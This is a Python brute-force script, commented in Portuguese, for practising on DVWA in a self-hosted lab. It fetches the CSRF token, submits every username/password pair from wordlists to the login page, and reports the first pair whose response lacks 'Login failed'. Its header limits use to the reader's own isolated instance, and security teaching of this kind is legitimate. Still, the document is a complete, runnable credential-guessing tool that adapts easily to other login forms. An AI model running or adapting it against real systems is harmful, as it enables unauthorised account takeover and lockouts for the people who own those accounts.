#!/usr/bin/env python3
"""
dvwa_bruteforce.py
------------------
Script de EXEMPLO para automatizar tentativas de login no formulário de
autenticação do DVWA (Damn Vulnerable Web Application), dentro de um
laboratório próprio e controlado.

USO AUTORIZADO APENAS:
Este script deve ser executado SOMENTE contra uma instância do DVWA que
você mesmo hospeda (ex.: em uma VM Metasploitable2/DVWA isolada em rede
host-only). Não utilize contra sistemas de terceiros ou sem autorização
explícita. O uso indevido de ferramentas de força bruta contra sistemas
que não são seus é ilegal.

Pré-requisitos:
    pip install requests beautifulsoup4

Como funciona:
1. Faz login na página DVWA para capturar o token CSRF (user_token).
2. Para cada combinação usuário/senha da wordlist, envia um POST para
   /login.php.
3. Analisa a resposta procurando pela mensagem de erro padrão do DVWA
   ("Login failed"). Se ela não aparecer, considera a tentativa válida.

Ajuste a variável DVWA_URL para o IP da sua VM.
"""

import sys
import time
import requests
from bs4 import BeautifulSoup

DVWA_URL = "http://127.0.0.1/DVWA"  # ajuste para o IP da sua VM DVWA
LOGIN_PATH = "/login.php"
USERLIST = "../wordlists/usuarios.txt"
PASSLIST = "../wordlists/senhas.txt"
DELAY_SECONDS = 1.0  # evita sobrecarregar o serviço e facilita a observação


def get_csrf_token(session: requests.Session) -> str:
    """Obtém o token CSRF (user_token) atual da página de login do DVWA."""
    resp = session.get(DVWA_URL + LOGIN_PATH)
    soup = BeautifulSoup(resp.text, "html.parser")
    token_input = soup.find("input", {"name": "user_token"})
    if not token_input:
        raise RuntimeError("Não foi possível localizar o user_token. Verifique DVWA_URL.")
    return token_input["value"]


def try_login(session: requests.Session, username: str, password: str) -> bool:
    """Tenta uma combinação usuário/senha e retorna True se parecer bem-sucedida."""
    token = get_csrf_token(session)
    data = {
        "username": username,
        "password": password,
        "Login": "Login",
        "user_token": token,
    }
    resp = session.post(DVWA_URL + LOGIN_PATH, data=data, allow_redirects=True)

    # DVWA exibe "Login failed" na página quando as credenciais estão erradas
    if "Login failed" in resp.text:
        return False
    return True


def load_lines(path: str):
    with open(path, "r", encoding="utf-8") as f:
        return [line.strip() for line in f if line.strip()]


def main():
    usuarios = load_lines(USERLIST)
    senhas = load_lines(PASSLIST)

    print(f"[*] Alvo: {DVWA_URL}{LOGIN_PATH}")
    print(f"[*] Testando {len(usuarios)} usuários x {len(senhas)} senhas "
          f"({len(usuarios) * len(senhas)} combinações)\n")

    for usuario in usuarios:
        session = requests.Session()
        for senha in senhas:
            try:
                sucesso = try_login(session, usuario, senha)
            except Exception as e:
                print(f"[!] Erro ao testar {usuario}:{senha} -> {e}")
                continue

            status = "SUCESSO" if sucesso else "falhou"
            print(f"[{status}] usuário='{usuario}' senha='{senha}'")

            if sucesso:
                print(f"\n[+] Credenciais válidas encontradas: {usuario}:{senha}")
                sys.exit(0)

            time.sleep(DELAY_SECONDS)

    print("\n[-] Nenhuma combinação válida encontrada na wordlist testada.")


if __name__ == "__main__":
    main()
